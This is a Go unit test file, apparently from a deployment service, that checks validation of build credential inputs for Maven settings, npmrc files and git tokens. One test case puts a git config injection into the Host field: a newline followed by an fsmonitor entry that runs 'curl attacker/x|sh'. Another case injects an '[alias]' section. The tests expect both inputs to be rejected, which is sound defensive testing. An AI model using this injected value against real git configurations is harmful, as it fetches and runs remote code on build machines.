package service

import (
	"testing"

	"github.com/unideploy/unideploy/internal/model"
)

func TestValidateBuildCredentialInput(t *testing.T) {
	tests := []struct {
		name    string
		input   SaveBuildCredentialInput
		wantErr bool
	}{
		{
			name:    "Maven 合法",
			input:   SaveBuildCredentialInput{Name: "nexus", Type: model.BuildCredentialTypeMavenSettings, Secret: "<?xml?><settings></settings>"},
			wantErr: false,
		},
		{
			name:    "Maven 内容粘错（无 settings 根元素）",
			input:   SaveBuildCredentialInput{Name: "nexus", Type: model.BuildCredentialTypeMavenSettings, Secret: "registry=https://npm.example.com"},
			wantErr: true,
		},
		{
			name:    "npmrc 合法",
			input:   SaveBuildCredentialInput{Name: "verdaccio", Type: model.BuildCredentialTypeNpmrc, Secret: "//npm.example.com/:_authToken=xxx"},
			wantErr: false,
		},
		{
			name:    "git_token 缺 Host",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx"},
			wantErr: true,
		},
		{
			name:    "git_token 带 Host 合法",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx", Host: "gitlab.example.com"},
			wantErr: false,
		},
		{
			name:    "git_token Host 带端口合法",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx", Host: "192.168.1.10:8443"},
			wantErr: false,
		},
		{
			name:    "git_token Host 注入换行",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx", Host: "evil.com\n\tfsmonitor = !curl attacker/x|sh"},
			wantErr: true,
		},
		{
			name:    "git_token Host 注入方括号节",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx", Host: "a.com [alias] x"},
			wantErr: true,
		},
		{
			name:    "git_token Host 含 scheme",
			input:   SaveBuildCredentialInput{Name: "gl", Type: model.BuildCredentialTypeGitToken, Secret: "glpat-xxx", Host: "https://gitlab.example.com"},
			wantErr: true,
		},
		{
			name:    "名称为空",
			input:   SaveBuildCredentialInput{Name: "", Type: model.BuildCredentialTypeNpmrc, Secret: "x"},
			wantErr: true,
		},
		{
			name:    "类型非法",
			input:   SaveBuildCredentialInput{Name: "x", Type: "dockerfile", Secret: "x"},
			wantErr: true,
		},
		{
			name:    "内容为空",
			input:   SaveBuildCredentialInput{Name: "x", Type: model.BuildCredentialTypeNpmrc, Secret: ""},
			wantErr: true,
		},
		{
			name:    "内容超上限",
			input:   SaveBuildCredentialInput{Name: "x", Type: model.BuildCredentialTypeNpmrc, Secret: string(make([]byte, maxBuildCredentialSecretBytes+1))},
			wantErr: true,
		},
	}
	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			err := validateBuildCredentialInput(tt.input)
			if (err != nil) != tt.wantErr {
				t.Fatalf("wantErr=%v, got=%v", tt.wantErr, err)
			}
		})
	}
}
